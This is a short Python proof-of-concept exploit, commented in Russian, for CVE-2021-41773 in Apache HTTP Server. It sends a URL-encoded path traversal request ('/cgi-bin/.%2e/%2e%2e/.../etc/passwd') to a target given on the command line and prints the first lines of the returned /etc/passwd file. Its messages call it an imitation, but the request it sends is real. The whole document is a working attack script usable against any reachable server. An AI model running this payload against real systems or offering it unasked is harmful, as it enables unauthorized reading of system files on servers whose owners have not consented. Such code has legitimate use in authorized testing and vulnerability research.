import requests
import sys

def main():
    if len(sys.argv) != 2:
        print("[-] Использование: python CVE-2021-41773_poc.py <http://target.com>")
        sys.exit(1)

    target_url = sys.argv[1]
    # Вредоносный путь для обхода директорий и чтения файла /etc/passwd
    path_traversal_payload = "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
    full_url = target_url.rstrip('/') + path_traversal_payload

    print(f"[*] Целевой URL: {full_url}")
    print("[*] Имитация атаки Path Traversal (CVE-2021-41773)...")

    try:
        response = requests.get(full_url, timeout=10, stream=True)

        if response.status_code == 200:
            print("[!] Потенциальная уязвимость обнаружена! Сервер вернул содержимое файла:")
            content_part = ""
            for i, line in enumerate(response.iter_lines(decode_unicode=True)):
                if line:
                    content_part += line + "\n"
                if i >= 5:  # Ограничиваем вывод первыми 6 строками
                    break
            print(content_part)
            print("[*] (Вывод обрезан для имитации PoC)")
        elif response.status_code == 403:
            print("[-] Уязвимость не подтверждена (доступ запрещен - 403). Возможно, сервер защищен.")
        else:
            print(f"[-] Уязвимость не подтверждена. Код ответа сервера: {response.status_code}")

    except requests.exceptions.RequestException as e:
        print(f"[-] Ошибка подключения к серверу: {e}")

if __name__ == "__main__":
    main()